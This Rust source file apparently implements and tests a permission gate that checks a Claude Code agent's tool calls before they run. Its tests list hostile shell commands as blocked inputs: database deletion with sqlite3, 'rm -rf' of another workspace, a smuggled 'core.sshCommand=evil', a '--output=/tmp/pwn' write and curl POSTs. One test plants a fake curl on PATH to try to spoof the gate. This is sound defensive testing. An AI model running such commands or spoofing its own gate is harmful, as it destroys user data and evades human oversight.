/// - the command executable word when it directly invokes a script under the session's OWN space
///   bot's `bin/` directory, and
/// - positional literal data arguments of a safe standalone `printf`/`echo` stage (when
///   `allow_literal_data_skip` is `true`).
/// Output redirections (excluding `/dev/null` and fd-dups like `2>&1`), non-skipped arguments,
/// and leading `VAR=val` assignments are all still strictly checked.
#[allow(clippy::too_many_arguments)]
fn collect_stage_mutation_path_candidates(
    store: &SessionStore,
    session_id: &str,
    stage: &ParsedStage,
    data_dir: &Path,
    stmt_cwds: &[PathBuf],
    vars: &HashMap<String, Vec<String>>,
    home: &str,
    data_dir_str: &str,
    allow_literal_data_skip: bool,
    out: &mut Vec<String>,
) {
    let mut idx = 0;
    while idx < stage.words.len() {
        let w = &stage.words[idx];
        if !w.was_quoted
            && matches!(
                w.text.as_str(),
                "if" | "then" | "else" | "elif" | "do" | "while" | "until" | "!" | "time" | "{"
            )
        {
            idx += 1;
        } else {
            break;
        }
    }

    let mut end = stage.words.len();
    while end > idx {
        let w = &stage.words[end - 1];
        if !w.was_quoted && matches!(w.text.as_str(), "}" | "done" | "fi" | "esac") {
            end -= 1;
        } else {
            break;
        }
    }

    let slice = &stage.words[idx..end];
    let mut cmd_idx = 0;
    while cmd_idx < slice.len() {
        if let Some((_, rhs)) = parse_var_assignment(&slice[cmd_idx]) {
            out.extend(extract_word_path_candidates(rhs, data_dir, vars));
            cmd_idx += 1;
        } else {
            break;
        }
    }

    if let Some(prog_word) = slice.get(cmd_idx) {
        let arg_words = &slice[cmd_idx + 1..];
        let had_control_or_group_wrapper = idx > 0 || end < stage.words.len();
        let skip_literal_data_args = is_safe_literal_data_writer_stage(
            stage,
            prog_word,
            arg_words,
            allow_literal_data_skip && !had_control_or_group_wrapper,
        );
        if !skip_literal_data_args {
            let is_own_bin_script = |word: &ParsedWord| {
                let expanded = expand_shell_vars(&word.text, vars, home, data_dir_str);
                !expanded.is_empty()
                    && expanded.iter().all(|p| {
                        stmt_cwds.iter().all(|cwd| {
                            is_own_space_bot_bin_script_path(store, session_id, &resolve_path(cwd, p))
                        })
                    })
            };
            // `bash|sh <own bin script> args…` (no shell options) runs the script just like
            // invoking it directly: the script word is exempt, every other arg is checked.
            let (prog_word, arg_words) = match arg_words.split_first() {
                Some((script, rest))
                    if !prog_word.was_quoted
                        && matches!(prog_word.text.as_str(), "bash" | "sh")
                        && !script.text.starts_with('-')
                        && is_own_bin_script(script) =>
                {
                    (script, rest)
                }
                _ => (prog_word, arg_words),
            };
            let invokes_bot_bin = is_own_bin_script(prog_word);
            if !invokes_bot_bin {
                out.extend(extract_word_path_candidates(
                    &prog_word.text,
                    data_dir,
                    vars,
                ));
            }
            for arg in arg_words {
                out.extend(extract_word_path_candidates(&arg.text, data_dir, vars));
                push_windows_word_candidates(&arg.text, vars, home, data_dir_str, out);
                if let Some(alt) = &arg.win_alt {
                    push_windows_word_candidates(alt, vars, home, data_dir_str, out);
                }
            }
            if !invokes_bot_bin {
                push_windows_word_candidates(&prog_word.text, vars, home, data_dir_str, out);
                if let Some(alt) = &prog_word.win_alt {
                    push_windows_word_candidates(alt, vars, home, data_dir_str, out);
                }
            }
        }
    }
    for word in &slice[..cmd_idx] {
        if let Some((_, rhs)) = parse_var_assignment(word) {
            push_windows_word_candidates(rhs, vars, home, data_dir_str, out);
        }
        if let Some((_, rhs)) = word.win_alt.as_deref().and_then(|a| a.split_once('=')) {
            push_windows_word_candidates(rhs, vars, home, data_dir_str, out);
        }
    }

    // Inspect ALL non-fd-dup, non-`/dev/null` redirection targets (including `<` and `<<<`)
    // so patterns like `read X <<< "$BIN"; touch "$X/evil.sh"` cannot smuggle protected paths.
    for redir in &stage.redirs {
        if !redir.is_fd_dup && !redir.target.is_empty() && redir.target != "/dev/null" {
            out.extend(extract_word_path_candidates(
                &redir.target,
                data_dir,
                vars,
            ));
            push_windows_word_candidates(&redir.target, vars, home, data_dir_str, out);
            if let Some(alt) = &redir.target_win_alt {
                push_windows_word_candidates(alt, vars, home, data_dir_str, out);
            }
        }
    }
}

/// Windows: adds an already-unquoted shell word (and its variable expansions) as a path
/// candidate when it looks like a path. The text extractor re-splits words as shell source,
/// which would drop the backslashes of `C:\...` (#HorsieDev/214). No-op elsewhere.
fn push_windows_word_candidates(
    text: &str,
    vars: &HashMap<String, Vec<String>>,
    home: &str,
    data_dir_str: &str,
    out: &mut Vec<String>,
) {
    if !cfg!(windows) {
        return;
    }
    for expanded in expand_shell_vars(text, vars, home, data_dir_str) {
        let candidate = if expanded.starts_with('-') {
            // `--out=C:\x`, `-oC:\x`.
            match expanded.split_once('=') {
                Some((_, v)) => v.to_string(),
                None if !expanded.starts_with("--") && expanded.len() > 2 => {
                    expanded.get(2..).unwrap_or_default().to_string()
                }
                None => continue,
            }
        } else {
            expanded
        };
        if candidate.contains(char::is_whitespace) && !word_is_absolute(&candidate) {
            // Data such as `printf '-n ../x\n'`; its parts are checked by the text extractor.
            continue;
        }
        // Path lists (`PATH=.:/c/x`) contribute each part too.
        let parts = horsie_core::native_path::path_list_parts(&candidate);
        for candidate in std::iter::once(candidate).chain(parts) {
            if let Some(guided) = fs_guided_backslash_reading(&candidate) {
                if !out.iter().any(|existing| existing == &guided) {
                    out.push(guided);
                }
            }
            if (word_has_separator(&candidate) || candidate == "..")
                && !out.iter().any(|existing| existing == &candidate)
            {
                out.push(candidate);
            }
        }
    }
}

/// Extracts candidate path tokens from a shell command, splitting on whitespace and shell
/// delimiters and expanding `$HOME` / `${HOME}` / `$TI_DATA_DIR` / `${TI_DATA_DIR}`.
fn extract_path_candidates(raw_cmd: &str, data_dir: &Path) -> Vec<String> {
    extract_path_candidates_with_vars(raw_cmd, data_dir, &HashMap::new())
}

fn extract_path_candidates_with_vars(
    raw_cmd: &str,
    data_dir: &Path,
    vars: &HashMap<String, Vec<String>>,
) -> Vec<String> {
    extract_path_candidates_inner(raw_cmd, data_dir, vars, true)
}

/// [`extract_path_candidates_with_vars`] for one already-unquoted word (a parsed argument or
/// redirection target). Skips the Windows pass, which parses shell SOURCE: re-parsing
/// unquoted text would turn `\\?\C:\x` into `\?C:x`. Windows readings of words come from
/// `push_windows_word_candidates` instead.
fn extract_word_path_candidates(
    word: &str,
    data_dir: &Path,
    vars: &HashMap<String, Vec<String>>,
) -> Vec<String> {
    extract_path_candidates_inner(word, data_dir, vars, false)
}

fn extract_path_candidates_inner(
    raw_cmd: &str,
    data_dir: &Path,
    vars: &HashMap<String, Vec<String>>,
    windows_pass: bool,
) -> Vec<String> {
    let home = std::env::var("HOME")
        .or_else(|_| std::env::var("USERPROFILE"))
        .unwrap_or_default();
    let data_dir_str = data_dir.to_string_lossy();
    let canon_data_dir = canonical_dir(data_dir);
    let canon_data_dir_str = canon_data_dir.to_string_lossy();

    let mut out = Vec::new();
    let unquote = |raw_tok: &str| -> String {
        let mut unquoted = String::with_capacity(raw_tok.len());
        let mut chars = raw_tok.chars();
        while let Some(c) = chars.next() {
            match c {
                '"' | '\'' => {}
                '\\' => {
                    if let Some(next) = chars.next() {
                        unquoted.push(next);
                    }
                }
                other => unquoted.push(other),
            }
        }
        unquoted
    };
    // Whole words that contain pattern groups (zsh `(a|b)`, extglob `@(..)`, braces `{a,b}`)
    // are also emitted as candidates, since splitting on `(`, `|`, `,` would break the path.
    // Windows: this pass unquotes lossily (every `\` is an escape, even inside quotes), so
    // `'C:\x'` would come out as the drive-relative `C:x`. Tokens with a backslash are read by
    // the Windows pass below and `push_windows_word_candidates` instead.
    let lossy_on_windows = |raw: &str| cfg!(windows) && raw.contains('\\');
    for raw_word in raw_cmd.split(|c: char| c.is_whitespace() || matches!(c, ';' | '&' | '>' | '<'))
    {
        if lossy_on_windows(raw_word) {
            continue;
        }
        let word = unquote(raw_word);
        let word = word.trim();
        if word.contains(['(', '|', ',']) {
            for expanded in expand_shell_vars(word, vars, &home, &data_dir_str) {
                if looks_like_path_token(&expanded, &data_dir_str, &canon_data_dir_str)
                    && !out.contains(&expanded)
                {
                    out.push(expanded);
                }
            }
        }
    }
    for raw_tok in raw_cmd.split(|c: char| {
        c.is_whitespace()
            || matches!(
                c,
                ';' | '|' | '&' | '>' | '<' | '(' | ')' | '`' | ',' | '='
            )
    }) {
        if lossy_on_windows(raw_tok) {
            continue;
        }
        // Strip embedded quotes and unescape shell backslashes (`b\in` -> `bin`) so
        // `"$HOME"/.ti/settings.json`, `'$HOME'/.ti/settings.json`, and `b\in/secret` stay
        // intact as single path tokens before variable expansion.
        let mut unquoted = String::with_capacity(raw_tok.len());
        let mut chars = raw_tok.chars().peekable();
        while let Some(c) = chars.next() {
            match c {
                '"' | '\'' => {}
                '\\' => {
                    if let Some(next) = chars.next() {
                        unquoted.push(next);
                    }
                }
                other => unquoted.push(other),
            }
        }
        let tok = unquoted.trim();
        if tok.is_empty() {
            continue;
        }
        if tok.starts_with('-') {
            // Also catch both absolute and relative paths attached directly to short flags
            // (e.g. `curl -o../../bots/.../evil.sh`, `curl -o../../settings.json`,
            // `curl -o$BIN/evil.sh`, `rm -f"$BIN/x"`).
            for expanded in expand_shell_vars(tok, vars, &home, &data_dir_str) {
                for needle in [data_dir_str.as_ref(), canon_data_dir_str.as_ref()] {
                    if !needle.is_empty() {
                        if let Some(idx) = expanded.find(needle) {
                            out.push(expanded[idx..].to_string());
                        }
                    }
                }
                for pat in ["../", "./", "~/"] {
                    if let Some(idx) = expanded.find(pat) {
                        out.push(expanded[idx..].to_string());
                    }
                }
                if let Some(idx) = expanded.find('/') {
                    // Only emit `/...` when not already covered by `../` / `./` / `~/`.
                    let candidate = &expanded[idx..];
                    if !out.iter().any(|existing| existing == candidate) {
                        out.push(candidate.to_string());
                    }
                }
                // Short flag `-<ch><rest>` where `<rest>` itself looks like a relative path
                // (e.g. `-obin/evil.sh` or `-f..`).
                if !expanded.starts_with("--") && expanded.len() > 2 {
                    let rest = &expanded[2..];
                    if looks_like_path_token(rest, &data_dir_str, &canon_data_dir_str)
                        && !out.iter().any(|existing| existing == rest)
                    {
                        out.push(rest.to_string());
                    }
                }
            }
            continue;
        }
        for expanded in expand_shell_vars(tok, vars, &home, &data_dir_str) {
            // A variable may expand to a flag with an attached path (`X=-o<path>; sort "$X"`).
            if expanded.starts_with('-') {
                for needle in [data_dir_str.as_ref(), canon_data_dir_str.as_ref()] {
                    if !needle.is_empty() {
                        if let Some(idx) = expanded.find(needle) {
                            out.push(expanded[idx..].to_string());
                        }
                    }
                }
                for pat in ["../", "./", "~", "/"] {
                    if let Some(idx) = expanded.find(pat) {
                        out.push(expanded[idx..].to_string());
                    }
                }
                if !expanded.starts_with("--") && expanded.len() > 2 {
                    let rest = &expanded[2..];
                    if looks_like_path_token(rest, &data_dir_str, &canon_data_dir_str) {
                        out.push(rest.to_string());
                    }
                }
            }
            if looks_like_path_token(&expanded, &data_dir_str, &canon_data_dir_str) {
                out.push(expanded.clone());
            }
            if expanded.contains(|c: char| {
                c.is_whitespace()
                    || matches!(
                        c,
                        ';' | '|' | '&' | '>' | '<' | '(' | ')' | '`' | ',' | '=' | '\'' | '"'
                    )
            }) {
                for sub in expanded.split(|c: char| {
                    c.is_whitespace()
                        || matches!(
                            c,
                            ';' | '|' | '&' | '>' | '<' | '(' | ')' | '`' | ',' | '=' | '\'' | '"'
                        )
                }) {
                    let sub = sub.trim();
                    if !sub.is_empty()
                        && looks_like_path_token(sub, &data_dir_str, &canon_data_dir_str)
                        && !out.iter().any(|existing| existing == sub)
                    {
                        out.push(sub.to_string());
                    }
                }
            }
        }
    }

    // Windows: the same words with backslashes kept where bash keeps them, plus paths attached
    // to short flags (`-oC:\x`) and `\`-separated relative paths.
    if cfg!(windows) && windows_pass {
        // A quoted string with spaces is data, not one path (the split above covers its parts),
        // unless it is an absolute path (`'C:\Users\John Smith\...'`).
        for word in shell_words(raw_cmd, false)
            .into_iter()
            .filter(|w| !w.contains(char::is_whitespace) || word_is_absolute(w))
        {
            for expanded in expand_shell_vars(&word, vars, &home, &data_dir_str) {
                let mut push = |s: &str| {
                    if !s.is_empty() && !out.iter().any(|existing| existing == s) {
                        out.push(s.to_string());
                    }
                };
                if expanded.starts_with('-') {
                    if let Some(idx) = expanded.find(['/', '\\']) {
                        push(&expanded[idx..]);
                    }
                    if !expanded.starts_with("--") && expanded.len() > 2 {
                        if let Some(rest) = expanded.get(2..) {
                            if looks_like_windows_path_token(rest, &data_dir_str, &canon_data_dir_str) {
                                push(rest);
                            }
                        }
                    }
                } else if looks_like_windows_path_token(&expanded, &data_dir_str, &canon_data_dir_str)
                    || expanded == ".."
                {
                    push(&expanded);
                }
                for part in horsie_core::native_path::path_list_parts(&expanded) {
                    if word_has_separator(&part) {
                        push(&part);
                    }
                }
            }
        }
    }

    // Also catch embedded data_dir paths attached to a short flag (e.g. `-f/path/to/.ti/ti.db`).
    for needle in [data_dir_str.as_ref(), canon_data_dir_str.as_ref()] {
        if needle.is_empty() {
            continue;
        }
        let mut search_from = 0;
        while let Some(idx) = raw_cmd[search_from..].find(needle) {
            let start = search_from + idx;
            let rest = &raw_cmd[start..];
            let end = rest
                .find(|c: char| {
                    c.is_whitespace()
                        || matches!(
                            c,
                            ';' | '|' | '&' | '>' | '<' | '(' | ')' | '\'' | '"' | '`' | ','
                        )
                })
                .unwrap_or(rest.len());
            let candidate = &rest[..end];
            if !candidate.is_empty() {
                out.push(candidate.to_string());
            }
            search_from = start + end.max(1);
        }
    }

    if cfg!(windows) {
        // N1: native paths inside code the shell parser can't see into (`perl -e`, `python
        // -c`, awk, node, ruby), found in the raw text with no shell parsing, in both modes.
        for expanded in expand_shell_vars(raw_cmd, vars, &home, &data_dir_str) {
            for p in scan_native_paths(&expanded) {
                if !out.contains(&p) {
                    out.push(p);
                }
            }
        }
        // The data-dir needle, case-insensitive and treating `\`, `\\` and `/` alike.
        let hay = normalized_for_search(raw_cmd);
        for needle in [data_dir_str.as_ref(), canon_data_dir_str.as_ref()] {
            let needle = normalized_for_search(needle);
            if needle.is_empty() {
                continue;
            }
            let mut from = 0;
            while let Some(idx) = hay[from..].find(&needle) {
                let start = from + idx;
                let rest = &hay[start..];
                let end = rest
                    .find(|c: char| {
                        matches!(c, ';' | '|' | '&' | '>' | '<' | '(' | ')' | '\'' | '"' | '`' | ',' | '\n')
                    })
                    .unwrap_or(rest.len());
                let candidate = rest[..end].trim_end().to_string();
                if !candidate.is_empty() && !out.contains(&candidate) {
                    out.push(candidate);
                }
                from = start + end.max(1);
            }
        }
    }

    out
}

fn expand_known_env_vars(tok: &str, home: &str, data_dir: &str) -> String {
    let mut s = tok.to_string();
    if cfg!(windows) && !home.is_empty() {
        // Boundary-aware, so `$HOMEDRIVE$HOMEPATH` isn't read as `$HOME` + `DRIVE`.
        if let Some(replaced) = replace_shell_var(&s, "HOME", home) {
            s = replaced;
        }
    } else if !home.is_empty() {
        s = s.replace("${HOME}", home).replace("$HOME", home);
    }
    if !data_dir.is_empty() {
        s = s
            .replace("${HORSIE_DATA_DIR}", data_dir)
            .replace("$HORSIE_DATA_DIR", data_dir)
            .replace("${TI_DATA_DIR}", data_dir)
            .replace("$TI_DATA_DIR", data_dir);
    }
    if cfg!(windows) && s.contains('$') {
        // Windows profile, temp and Program Files dirs that Git Bash inherits (shared with the
        // native policy).
        s = horsie_core::native_path::expand_windows_env_vars(&s);
    }
    s
}

/// [`looks_like_path_token`] plus Windows separators and drives, for the Windows-only passes
/// whose words keep their backslashes. (The Unix pass strips backslashes as escapes, so its
/// leftovers like `\?C:Users` from `\\?\C:\Users` must not count as Windows paths.)
fn looks_like_windows_path_token(tok: &str, data_dir_str: &str, canon_data_dir_str: &str) -> bool {
    word_has_separator(tok)
        || word_is_absolute(tok)
        || looks_like_path_token(tok, data_dir_str, canon_data_dir_str)
}

fn looks_like_path_token(tok: &str, data_dir_str: &str, canon_data_dir_str: &str) -> bool {
    tok.starts_with('/')
        || tok.starts_with('~')
        || tok.starts_with("./")
        || tok.starts_with("../")
        || tok == ".."
        || tok.contains('/')
        || (!data_dir_str.is_empty() && tok.contains(data_dir_str))
        || (!canon_data_dir_str.is_empty() && tok.contains(canon_data_dir_str))
}

#[cfg(test)]
#[path = "claude_code_gate_windows_matrix.rs"]
mod windows_matrix;

#[cfg(test)]
mod tests {
    use super::*;
    use crate::mcp_bridge::{BridgePolicy, LocalMcpBridge};
    use crate::session_store::{BUILTIN_TI_SESSION_ID, ROOT_SPACE_ID};
    use std::process::Stdio;
    use horsie_core::{
        Agent, ClassifierConfig, ExtensionHost, ProviderRegistry, QuestionBroker, ThinkingLevel,
        ToolContext, ToolRegistry,
    };
    use tokio::io::AsyncWriteExt;

    fn make_temp_dir(prefix: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("{prefix}-{}", new_id()));
        std::fs::create_dir_all(&dir).expect("create temp dir");
        dir
    }

    fn make_config(
        session_id: &str,
        working_dir: &Path,
        mode: PermissionMode,
        unattended: bool,
    ) -> AgentRunConfig {
        AgentRunConfig {
            session_id: session_id.to_string(),
            provider_id: "claude_code".to_string(),
            model_id: "sonnet".to_string(),
            working_dir: working_dir.to_path_buf(),
            system_prompt: None,
            max_tokens: None,
            temperature: None,
            thinking_level: None,
            max_subagents: 1,
            permission_mode: mode,
            unattended,
            classifier: ClassifierConfig::default(),
            allowed_tools: None,
        }
    }

    async fn run_hook_script(script: &Path, stdin_bytes: &[u8]) -> (i32, String, String) {
        // Windows can't exec a `.sh`; Claude Code runs hooks there through Git Bash.
        let mut command = match horsie_core::git_bash::git_bash() {
            Some(git_bash) if cfg!(windows) => {
                let mut c = tokio::process::Command::new(&git_bash.bash);
                c.arg(script);
                c
            }
            _ => tokio::process::Command::new(script),
        };
        let mut child = command
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("spawn pre_tool_use.sh");
        if let Some(mut stdin) = child.stdin.take() {
            stdin.write_all(stdin_bytes).await.expect("write stdin");
            drop(stdin);
        }
        let out = child.wait_with_output().await.expect("wait hook script");
        (
            out.status.code().unwrap_or(-1),
            String::from_utf8_lossy(&out.stdout).to_string(),
            String::from_utf8_lossy(&out.stderr).to_string(),
        )
    }

    #[cfg(unix)] // Unix-only: allows `df -h /`; under Git Bash `/` is the Git for Windows root in Program Files, a sensitive dir. Windows twin: windows_matrix_maintainer (#HorsieDev/214)
    #[tokio::test]
    async fn maintainer_full_auto_blocks_workspace_space_memory_and_ti_state_but_allows_own_bot_dir()
    {
        let dir = make_temp_dir("ti-cc-gate-maintainer");
        let store = SessionStore::open(&dir).expect("open store");
        let space_a = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("create space b");
        let bot_a = store
            .ensure_space_bot(&space_a.id, ThinkingLevel::Off)
            .expect("ensure bot a");
        let bot_b = store
            .ensure_space_bot(&space_b.id, ThinkingLevel::Off)
            .expect("ensure bot b");

        let ws_a = store.workspace_dir(&space_a.id);
        std::fs::create_dir_all(&ws_a).expect("create ws_a");
        let space_a_mem = store.space_memory_dir(&space_a.id);
        std::fs::create_dir_all(&space_a_mem).expect("create space_a_mem");
        let bot_a_mem = store.bot_memory_dir(&bot_a.id);
        std::fs::create_dir_all(&bot_a_mem).expect("create bot_a_mem");
        let bot_a_custom = store.bot_custom_plugins_dir(&bot_a.id);
        std::fs::create_dir_all(&bot_a_custom).expect("create bot_a_custom");

        let approval_broker = ApprovalBroker::new();
        let (events, _rx) = broadcast::channel(64);
        let gate_dir = dir.join("gate-dir");
        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            approval_broker,
            events,
            bot_a.session_id.clone(),
            gate_dir.clone(),
        );

        // Test both attended and unattended in Full Auto: maintainer blocks must NEVER prompt or allow.
        for unattended in [false, true] {
            let cfg = make_config(&bot_a.session_id, &ws_a, PermissionMode::FullAuto, unattended);

            // 1. Project workspace write -> BLOCKED
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Write",
                        "tool_input": { "file_path": ws_a.join("src/lib.rs").to_string_lossy() },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_err(), "workspace Write must be blocked (unattended={unattended})");

            // 2. Shared space memory write -> BLOCKED
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Edit",
                        "tool_input": { "file_path": space_a_mem.join("index.md").to_string_lossy() },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_err(), "shared space memory Edit must be blocked");

            // 3. Ti DB and settings.json -> BLOCKED
            for sensitive in [dir.join("ti.db"), dir.join("settings.json")] {
                let res = gate
                    .evaluate(
                        &json!({
                            "tool_name": "Write",
                            "tool_input": { "file_path": sensitive.to_string_lossy() },
                            "cwd": ws_a.to_string_lossy()
                        }),
                        &cfg,
                        CancellationToken::new(),
                    )
                    .await;
                assert!(
                    res.is_err(),
                    "sensitive Ti file {} must be blocked",
                    sensitive.display()
                );
            }

            // 4. NotebookEdit outside bot_dir -> BLOCKED
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "NotebookEdit",
                        "tool_input": { "notebook_path": ws_a.join("nb.ipynb").to_string_lossy() },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_err(), "NotebookEdit in workspace must be blocked");

            // 5. Mutating Bash (sqlite3, rm, redirect) -> BLOCKED
            for cmd in [
                format!("sqlite3 {} \"DELETE FROM spaces\"", dir.join("ti.db").display()),
                format!("echo '{{}}' > {}", dir.join("settings.json").display()),
                format!("rm -rf {}", store.workspace_dir(&space_b.id).display()),
            ] {
                let res = gate
                    .evaluate(
                        &json!({
                            "tool_name": "Bash",
                            "tool_input": { "command": cmd },
                            "cwd": ws_a.to_string_lossy()
                        }),
                        &cfg,
                        CancellationToken::new(),
                    )
                    .await;
                assert!(res.is_err(), "mutating bash '{cmd}' must be blocked");
            }

            // 6. Background Bash & subagents -> BLOCKED
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": "ls", "run_in_background": true },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_err(), "background bash must be blocked for maintainer");

            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Agent",
                        "tool_input": { "prompt": "do work" },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_err(), "Agent subagent must be blocked for maintainer");

            // 7. Cross-space read -> BLOCKED
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Read",
                        "tool_input": { "file_path": bot_b.bot_dir.join("agent.md").to_string_lossy() },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_err(), "reading another bot's files must be blocked");

            // 8. Own bot_dir/memory/ and own bot_dir/plugins/custom/skills/ -> ALLOWED!
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Write",
                        "tool_input": { "file_path": bot_a_mem.join("notes.md").to_string_lossy() },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_ok(), "own bot_dir/memory/ write must succeed: {res:?}");

            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Write",
                        "tool_input": { "file_path": bot_a_custom.join("skills/helper/SKILL.md").to_string_lossy() },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_ok(), "own bot_dir/plugins/custom/skills/ write must succeed: {res:?}");

            // 9. Non-custom plugin dir inside bot_plugins_dir -> BLOCKED
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Write",
                        "tool_input": { "file_path": store.bot_plugins_dir(&bot_a.id).join("other/SKILL.md").to_string_lossy() },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_err(), "non-custom bot plugin write must be blocked");

            // 10. Strictly read-only Bash -> ALLOWED (including widened check-in allowlist)
            for cmd in [
                "ls -la && git status".to_string(),
                "date -u".to_string(),
                "df -h /".to_string(),
                "ps aux".to_string(),
                "curl -s https://example.com/apps.json".to_string(),
                format!("git -C {} status", ws_a.display()),
                format!("git -C {} log --oneline -3", ws_a.display()),
                format!("git -C {} diff", ws_a.display()),
                format!("git -C {} worktree list", ws_a.display()),
            ] {
                let res = gate
                    .evaluate(
                        &json!({
                            "tool_name": "Bash",
                            "tool_input": { "command": cmd },
                            "cwd": ws_a.to_string_lossy()
                        }),
                        &cfg,
                        CancellationToken::new(),
                    )
                    .await;
                assert!(res.is_ok(), "read-only bash '{cmd}' must be allowed: {res:?}");
            }

            // 10b. Mutating / cross-space variants of widened commands -> BLOCKED
            let ws_b = store.workspace_dir(&space_b.id);
            let mut blocked_cmds = vec![
                format!("git -C {} status", ws_b.display()),
                format!("git -C{} status", ws_b.display()),
                format!("git -C\"{}\" status", ws_b.display()),
                format!("git -C../{} status", space_b.id),
                format!("git --git-dir={}/.git status", ws_b.display()),
                format!("git --git-dir=\"{}/.git\" status", ws_b.display()),
                format!("git --work-tree={} status", ws_b.display()),
                format!("git -C {} commit -m x", ws_a.display()),
                format!("git -C {} push", ws_a.display()),
                format!("git -C {} reset --hard", ws_a.display()),
                "git -c core.sshCommand=evil status".to_string(),
                "git diff $'--output=/tmp/pwn'".to_string(),
                "curl -X POST https://example.com/api".to_string(),
                "curl -d foo https://example.com/api".to_string(),
                "curl -o /tmp/x https://example.com/apps.json".to_string(),
                "date > /tmp/x".to_string(),
                "df -h / && rm -rf /tmp/x".to_string(),
            ];
            if let Ok(home) = std::env::var("HOME") {
                if let Ok(rel) = ws_b.strip_prefix(&home) {
                    blocked_cmds.push(format!("git -C~/{} status", rel.display()));
                }
            }
            for cmd in blocked_cmds {
                let res = gate
                    .evaluate(
                        &json!({
                            "tool_name": "Bash",
                            "tool_input": { "command": cmd },
                            "cwd": ws_a.to_string_lossy()
                        }),
                        &cfg,
                        CancellationToken::new(),
                    )
                    .await;
                assert!(res.is_err(), "unsafe/cross-space bash '{cmd}' must be blocked");
            }

            // 11. Bridged Ti MCP tools -> ALLOWED (governed by LocalMcpBridge + BridgePolicy)
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "mcp__ti__space_sessions",
                        "tool_input": { "action": "list" },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_ok(), "mcp__ti__* tools must pass through");
        }

        // 12. Horsie Root bot (`BUILTIN_TI_SESSION_ID`) is also enforced as a maintainer.
        let _root_bot = store
            .ensure_space_bot(ROOT_SPACE_ID, ThinkingLevel::Off)
            .expect("ensure root bot");
        let root_gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            BUILTIN_TI_SESSION_ID.to_string(),
            gate_dir,
        );
        let root_cfg = make_config(BUILTIN_TI_SESSION_ID, &dir, PermissionMode::FullAuto, true);
        let root_db_res = root_gate
            .evaluate(
                &json!({
                    "tool_name": "Bash",
                    "tool_input": { "command": format!("sqlite3 {} \"DELETE FROM spaces\"", dir.join("ti.db").display()) },
                    "cwd": dir.to_string_lossy()
                }),
                &root_cfg,
                CancellationToken::new(),
            )
            .await;
        assert!(root_db_res.is_err(), "Horsie root bot must not mutate ti.db");

        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #HorsieDev/214 F4: the hook script runs no program through PATH, so a fake `curl` (or
    /// `tail`/`sed`) that prints "200" can't open the gate. Runs on every OS.
    #[tokio::test]
    async fn hook_script_ignores_fake_curl_on_path() {
        let curl = horsie_core::git_bash::trusted_curl(&horsie_core::paths::data_dir());
        let script = build_hook_script("http://127.0.0.1:9/gate", "tok", curl.as_deref());
        for needle in ["command -v", "| tail", "| sed", "$(which"] {
            assert!(!script.contains(needle), "hook script must not look up `{needle}`:\n{script}");
        }
        let no_curl = build_hook_script("http://127.0.0.1:9/gate", "tok", None);
        assert!(no_curl.contains("exit 2") && !no_curl.contains("ALLOW=1"));
        let Some(curl) = curl else {
            return; // No system curl here: the script blocks everything (checked above).
        };
        assert!(script.contains(&curl.to_string_lossy().replace('\\', "/")));

        let dir = make_temp_dir("ti-cc-gate-fake-curl");
        let fake_bin = dir.join("bin");
        std::fs::create_dir_all(&fake_bin).unwrap();
        for name in ["curl", "tail", "sed"] {
            write_file_with_mode(
                &fake_bin.join(name),
                b"#!/bin/sh\ncat >/dev/null 2>&1; printf 'ok\\n200'\n",
                0o755,
            )
            .unwrap();
        }
        let script_path = dir.join("pre_tool_use.sh");
        write_file_with_mode(&script_path, script.as_bytes(), 0o700).unwrap();
        let path = std::env::join_paths(
            std::iter::once(fake_bin.clone())
                .chain(std::env::split_paths(&std::env::var_os("PATH").unwrap_or_default())),
        )
        .unwrap();
        let mut command = match horsie_core::git_bash::git_bash() {
            Some(g) if cfg!(windows) => {
                let mut c = tokio::process::Command::new(&g.bash);
                c.arg(&script_path);
                c
            }
            _ => tokio::process::Command::new(&script_path),
        };
        let mut child = command
            .env("PATH", path)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("spawn hook script");
        if let Some(mut stdin) = child.stdin.take() {
            stdin.write_all(br#"{"tool_name":"Bash"}"#).await.unwrap();
        }
        let out = child.wait_with_output().await.unwrap();
        assert_eq!(
            out.status.code(),
            Some(2),
            "the gate is unreachable, so the call must be blocked despite the fake curl: {}",
            String::from_utf8_lossy(&out.stderr)
        );
